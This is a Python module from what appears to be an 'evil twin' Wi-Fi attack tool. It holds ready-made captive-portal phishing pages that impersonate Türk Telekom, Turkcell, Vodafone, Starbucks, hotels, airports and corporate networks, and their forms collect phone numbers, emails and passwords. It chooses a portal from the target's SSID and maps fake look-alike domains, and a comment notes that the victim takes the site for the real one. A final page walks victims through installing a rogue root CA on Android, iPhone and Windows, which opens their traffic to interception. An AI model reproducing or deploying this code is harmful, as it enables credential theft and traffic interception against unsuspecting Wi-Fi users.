# -*- coding: utf-8 -*-
"""
Crypton Evil Twin - Profesyonel Captive Portal Şablonları
Her şablon mobil uyumlu, logo ve gerçek marka görünümüne yakın tasarlanmıştır.
Yeni şablon eklemek için: TEMPLATES sözlüğüne yeni bir HTML ekleyin.
"""

_BASE_CSS = """
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',Roboto,Arial,sans-serif;min-height:100vh;display:flex;
justify-content:center;align-items:center;padding:20px}
.card{width:100%;max-width:380px;background:#fff;border-radius:16px;
box-shadow:0 10px 40px rgba(0,0,0,.25);overflow:hidden;text-align:center}
.logo{padding:28px 20px 10px;display:flex;justify-content:center;align-items:center}
.body{padding:10px 30px 30px}
h2{font-size:20px;margin-bottom:6px}
p.sub{font-size:13px;color:#888;margin-bottom:18px}
input{width:100%;padding:13px 14px;margin:7px 0;border:1px solid #d8d8d8;
border-radius:8px;font-size:15px;outline:none}
input:focus{border-color:#444}
button{width:100%;padding:13px;margin-top:12px;border:none;border-radius:8px;
font-size:15px;font-weight:600;color:#fff;cursor:pointer}
.foot{font-size:11px;color:#aaa;padding:0 20px 18px}
.wifi-badge{display:inline-flex;align-items:center;gap:6px;background:#f2f2f2;
color:#555;font-size:12px;padding:6px 12px;border-radius:20px;margin-bottom:14px}
"""


def _page(body_html, bg, extra_css=""):
    return f"""<!DOCTYPE html>
<html lang="tr"><head><meta charset="utf-8">
<title>WiFi Giriş</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>{_BASE_CSS} body{{background:{bg};}} {extra_css}
.certbar{{position:fixed;bottom:10px;left:50%;transform:translateX(-50%);
background:rgba(0,0,0,.55);color:#fff;padding:8px 14px;border-radius:20px;
font-size:12px;white-space:nowrap}}
.certbar a{{color:#9ee7ff;text-decoration:none}}
</style></head>
<body><div class="card">{body_html}</div>
<div class="certbar">🔒 <a href="/cert-setup">Wi-Fi sertifikasını kur</a></div>
</body></html>"""


def _form(btn_color, extra_field="", btn_text="Bağlan"):
    return f"""
<form method="POST" action="/login">
{extra_field}
<input name="email" placeholder="Cep Telefonu / E-posta" required>
<input name="password" type="password" placeholder="Şifre" required>
<button style="background:{btn_color}">{btn_text}</button>
</form>"""


# ---------------- Şablonlar ----------------

TEMPLATES = {}

# 1) Türk Telekom (güncel logo: mor rounded kare + orbit işareti + küçük harf yazı)
TEMPLATES["turk_telekom"] = _page(f"""
<div class="logo">
  <svg width="190" height="56" viewBox="0 0 190 56">
    <rect x="0" y="2" width="52" height="52" rx="14" fill="#4C2D92"/>
    <circle cx="26" cy="28" r="12" stroke="#ffffff" stroke-width="4.5" fill="none"/>
    <circle cx="38" cy="16" r="5" fill="#ffffff"/>
    <text x="62" y="36" fill="#4C2D92" font-size="17" font-weight="600"
          font-family="'Segoe UI',Arial">türk telekom</text>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 TT Wifi</div>
  <h2>WiFigo Ağına Hoş Geldiniz</h2>
  <p class="sub">Devam etmek için cep telefonu numaranızla giriş yapın.</p>
  {_form("#4C2C92", btn_text="Giriş Yap")}
</div>
<div class="foot">Türk Telekom Wifi hizmeti aboneliğinize dahildir.</div>
""", "linear-gradient(160deg,#4C2C92 0%,#7b4fd1 100%)")

# 2) Turkcell Superonline
TEMPLATES["turkcell"] = _page(f"""
<div class="logo">
  <svg width="230" height="44" viewBox="0 0 230 44">
    <rect x="0" y="6" width="120" height="32" rx="16" fill="#FFC800"/>
    <text x="60" y="28" text-anchor="middle" fill="#0033A0" font-size="16"
          font-weight="bold" font-family="Arial">TURKCELL</text>
    <text x="128" y="28" fill="#1a1a1a" font-size="16" font-weight="bold"
          font-family="Arial">Süperonline</text>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 SuperWiFi</div>
  <h2>Süperonline WiFi</h2>
  <p class="sub">Ücretsiz internete bağlanmak için giriş yapın.</p>
  {_form("#FFC800", btn_text="Bağlan")}
</div>
<div class="foot">© Turkcell Superonline - Tüm hakları saklıdır.</div>
""", "linear-gradient(160deg,#ffd966 0%,#ffbf00 100%)")

# 3) Vodafone (güncel logo: kırmızı daire içinde beyaz konuşma balonu/comma işareti)
TEMPLATES["vodafone"] = _page(f"""
<div class="logo">
  <svg width="60" height="60" viewBox="0 0 60 60">
    <circle cx="30" cy="30" r="28" fill="#e60000"/>
    <path d="M35.5 9.5c-9 3.4-14.5 11.4-14.5 20.6 0 10.4 7 18.6 16.5 20.4
             4.2-3.4 6.8-8.8 6.8-14.8 0-10.4-4-18.9-8.8-26.2z" fill="#ffffff"/>
    <circle cx="33" cy="30" r="8.5" fill="#e60000" opacity="0"/>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 Vodafone WiFi</div>
  <h2>Vodafone WiFi Hoş Geldiniz</h2>
  <p class="sub">Numaranızla giriş yapın, internet saniyeler içinde açılır.</p>
  {_form("#E60000", btn_text="Bağlan")}
</div>
<div class="foot">Vodafone_Free_WiFi ağına bağlandınız.</div>
""", "linear-gradient(160deg,#ff5c5c 0%,#e60000 100%)")

# 4) Starbucks
TEMPLATES["starbucks_wifi"] = _page(f"""
<div class="logo">
  <svg width="52" height="52" viewBox="0 0 52 52">
    <circle cx="26" cy="26" r="24" fill="#00704A"/>
    <circle cx="26" cy="26" r="19" fill="none" stroke="#fff" stroke-width="2"/>
    <text x="26" y="32" text-anchor="middle" fill="#fff" font-size="18">☕</text>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 Starbucks WiFi</div>
  <h2>Starbucks WiFi</h2>
  <p class="sub">Mağazamızda ücretsiz sınırsız internet. Giriş yapmanız yeterli.</p>
  {_form("#00704A", btn_text="Wi-Fi'a Bağlan")}
</div>
<div class="foot">Starbucks Coffee Company - Terms of Use</div>
""", "linear-gradient(160deg,#00704A 0%,#0aa06e 100%)")

# 5) Otel / Misafir WiFi
TEMPLATES["hotel"] = _page(f"""
<div class="logo">
  <svg width="50" height="50" viewBox="0 0 50 50">
    <rect x="4" y="4" width="42" height="42" rx="8" fill="#1a3a5c"/>
    <text x="25" y="32" text-anchor="middle" fill="#d4af37" font-size="20" font-family="Georgia">H</text>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 OTEL-GUEST</div>
  <h2>Misafir WiFi</h2>
  <p class="sub">Oda numaranız ve soyadınızla giriş yapabilirsiniz.</p>
  {_form("#1a5c9e", extra_field='<input name="room" placeholder="Oda No (örn: 305)" required>',
         btn_text="İnternete Bağlan")}
</div>
<div class="foot">Resepsiyondan WiFi kodu alabilirsiniz. İyi konaklamalar.</div>
""", "linear-gradient(160deg,#1a3a5c 0%,#2d6da3 100%)")

# 6) Kurumsal / Şirket
TEMPLATES["corporate"] = _page(f"""
<div class="logo">
  <svg width="46" height="46" viewBox="0 0 46 46">
    <rect x="4" y="4" width="38" height="38" rx="6" fill="#0f2b46"/>
    <rect x="12" y="16" width="6" height="18" fill="#4da3ff"/>
    <rect x="20" y="10" width="6" height="24" fill="#4da3ff"/>
    <rect x="28" y="20" width="6" height="14" fill="#4da3ff"/>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 Kurumsal Ağ</div>
  <h2>Şirket Ağı Erişim</h2>
  <p class="sub">Kurumsal hesabınızla oturum açın.</p>
  {_form("#0f2b46", btn_text="Oturum Aç")}
</div>
<div class="foot">Yetkisiz erişim denemeleri kayıt altına alınır.</div>
""", "linear-gradient(160deg,#0f2b46 0%,#2d6da3 100%)")

# 7) Havalimanı
TEMPLATES["airport"] = _page(f"""
<div class="logo">
  <svg width="50" height="50" viewBox="0 0 50 50">
    <circle cx="25" cy="25" r="22" fill="#003b7a"/>
    <text x="25" y="33" text-anchor="middle" fill="#fff" font-size="22">✈</text>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 AIRPORT-FREE</div>
  <h2>Ücretsiz Havalimanı WiFi</h2>
  <p class="sub">Uçuşunuzu beklerken ücretsiz internetin tadını çıkarın.</p>
  {_form("#003b7a", btn_text="Bağlan")}
</div>
<div class="foot">Süre sınırı: 60 dakika / oturum</div>
""", "linear-gradient(160deg,#003b7a 0%,#1a6fc4 100%)")

# 8) Klasik / Genel (geliştirilmiş)
TEMPLATES["generic"] = _page(f"""
<div class="logo">
  <svg width="54" height="54" viewBox="0 0 54 54">
    <circle cx="27" cy="27" r="25" fill="#22223b"/>
    <path d="M14 24a19 19 0 0 1 26 0" stroke="#7ee8a2" stroke-width="3.5" fill="none" stroke-linecap="round"/>
    <path d="M19 30a12 12 0 0 1 16 0" stroke="#7ee8a2" stroke-width="3.5" fill="none" stroke-linecap="round"/>
    <circle cx="27" cy="37" r="3" fill="#7ee8a2"/>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 Free_WiFi</div>
  <h2>Ücretsiz WiFi</h2>
  <p class="sub">İnternete bağlanmak için giriş yapın.</p>
  {_form("#22223b", btn_text="Bağlan")}
</div>
<div class="foot">Güvenli bağlantı - TLS/SSL ile korunmaktadır.</div>
""", "linear-gradient(160deg,#22223b 0%,#4a4e69 100%)")

# Sıralama (combobox'ta görünme sırası)
TEMPLATE_ORDER = ["turk_telekom", "turkcell", "vodafone", "starbucks_wifi",
                  "hotel", "corporate", "airport", "generic"]

TEMPLATE_LABELS = {
    "turk_telekom": "Türk Telekom WiFigo",
    "turkcell": "Turkcell Süperonline",
    "vodafone": "Vodafone WiFi",
    "starbucks_wifi": "Starbucks",
    "hotel": "Otel Misafir WiFi",
    "corporate": "Kurumsal / Şirket",
    "airport": "Havalimanı Ücretsiz",
    "generic": "Genel (Ücretsiz WiFi)",
}


def get_portal_html(template):
    """Şablon adına göre HTML döndürür; bilinmeyen isimde generic kullanılır."""
    return TEMPLATES.get(template, TEMPLATES["generic"])


# SSID içindeki anahtar kelime -> otomatik portal şablonu
SSID_TEMPLATE_HINTS = [
    ("turk telekom", "turk_telekom"), ("turktelekom", "turk_telekom"),
    ("turk_telekom", "turk_telekom"), ("turk-telekom", "turk_telekom"),
    ("ttwifi", "turk_telekom"), ("tt wifi", "turk_telekom"),
    ("tt_wifi", "turk_telekom"), ("wifigo", "turk_telekom"),
    ("turkcell", "turkcell"), ("superonline", "turkcell"),
    ("vodafone", "vodafone"),
    ("starbucks", "starbucks_wifi"),
    ("otel", "hotel"), ("hotel", "hotel"), ("marriott", "hotel"),
    ("hilton", "hotel"), ("resort", "hotel"),
    ("airport", "airport"), ("havaliman", "airport"),
    ("corp", "corporate"), ("sirket", "corporate"),
    ("şirket", "corporate"), ("company", "corporate"),
]


def pick_template_for_ssid(ssid):
    """SSID'ye bakarak uygun portal şablonunu tahmin eder; yoksa None."""
    s = (ssid or "").lower().replace("-", " ").replace("_", " ")
    if not s:
        return None
    for key, tpl in SSID_TEMPLATE_HINTS:
        if key.replace("-", " ").replace("_", " ") in s:
            return tpl
    return None


# Her şablonun adres çubuğunda görünecek gerçekçi alan adı.
# dnsmasq tüm alan adlarını 10.0.0.1'e çevirdiği için bu adresler
# sahte ağ içinde sorunsuz çalışır ve kurban gerçek site sanır.
PORTAL_DOMAINS = {
    "turk_telekom": "wifi.turktelekom.com.tr",
    "turkcell": "wifi.turkcell.com.tr",
    "vodafone": "wifi.vodafone.com.tr",
    "starbucks_wifi": "wifi.starbucks.com.tr",
    "hotel": "wifi.otelim.com.tr",
    "corporate": "portal.sirket.local",
    "airport": "wifi.havalimani.com.tr",
    "generic": "wifi.baglan.com",
}
DEFAULT_DOMAIN = PORTAL_DOMAINS["generic"]


def get_portal_domain(template):
    return PORTAL_DOMAINS.get(template, DEFAULT_DOMAIN)


# ---------------- Sertifika Kurulum Rehberi ----------------

def cert_guide_html(domain="wifi.turktelekom.com.tr", ca_url="http://10.0.0.1/ca.crt"):
    """Kurbana gösterilecek CA kurulum rehberi (cihaz tipine göre adımlar)."""
    steps = """
<div class="tabs">
  <div class="tab"><h3>📱 Android</h3>
    <ol><li>Aşağıdaki bağlantıya dokunun, sertifika dosyasını indirin.</li>
    <li><b>Ayarlar → Güvenlik → Şifreleme ve kimlik bilgileri → CA sertifikası yükle</b> yolunu izleyin.</li>
    <li>İndirdiğiniz <b>ca.crt</b> dosyasını seçin ve yükleyin.</li>
    <li>Wi-Fi bağlantısını kesip yeniden bağlanın.</li></ol></div>
  <div class="tab"><h3>🍎 iPhone / iPad</h3>
    <ol><li>Aşağıdaki bağlantıyı Safari ile açın.</li>
    <li>"Profili İndir" seçeneğini onaylayın.</li>
    <li><b>Ayarlar → Genel → VPN ve Cihaz Yönetimi</b> bölümünden profili yükleyin.</li>
    <li><b>Ayarlar → Genel → Hakkında → Sertifika Güven Ayarları</b>nda anahtarı açın.</li></ol></div>
  <div class="tab"><h3>💻 Windows</h3>
    <ol><li>Aşağıdaki bağlantıyı indirin.</li>
    <li>Dosyaya çift tıklayın → <b>Sertifika Yükle</b>.</li>
    <li>"Tüm Sertifika Deposu" seçin → <b>Güvenilen Kök Sertifika Yetkilileri</b>.</li></ol></div>
</div>"""
    return _page(f"""
<div class="logo">
  <svg width="60" height="60" viewBox="0 0 60 60">
    <circle cx="30" cy="30" r="27" fill="#4C2D92"/>
    <text x="30" y="40" text-anchor="middle" fill="#fff" font-size="26">🔒</text>
  </svg>
</div>
<div class="body">
  <div class="wifi-badge">📶 GÜVENLİ BAĞLANTI</div>
  <h2>Wi-Fi Sertifikası Kurulumu</h2>
  <p class="sub">Kesintisiz ve güvenli internet için cihazınıza
  <b>{domain}</b> sertifikasını kurun. Sadece 30 saniye sürer.</p>
  {steps}
  <p style="margin-top:14px"><a href="{ca_url}"
     style="display:inline-block;background:#4C2D92;color:#fff;padding:12px 22px;
     border-radius:8px;text-decoration:none;font-weight:600">📥 Sertifikayı İndir (ca.crt)</a></p>
  <p class="sub" style="margin-top:12px">Kurulum sonrası bu sayfayı kapatabilirsiniz.</p>
</div>
""", "linear-gradient(160deg,#4C2D92 0%,#7b4fd1 100%)",
        extra_css=".tab{background:#f6f5fa;border:1px solid #e5e1f0;border-radius:10px;"
                  "padding:12px 14px;text-align:left;margin:8px 0;font-size:13px}"
                  ".tab h3{font-size:14px;margin-bottom:6px}"
                  ".tab ol{margin-left:18px;color:#444;line-height:1.5}")
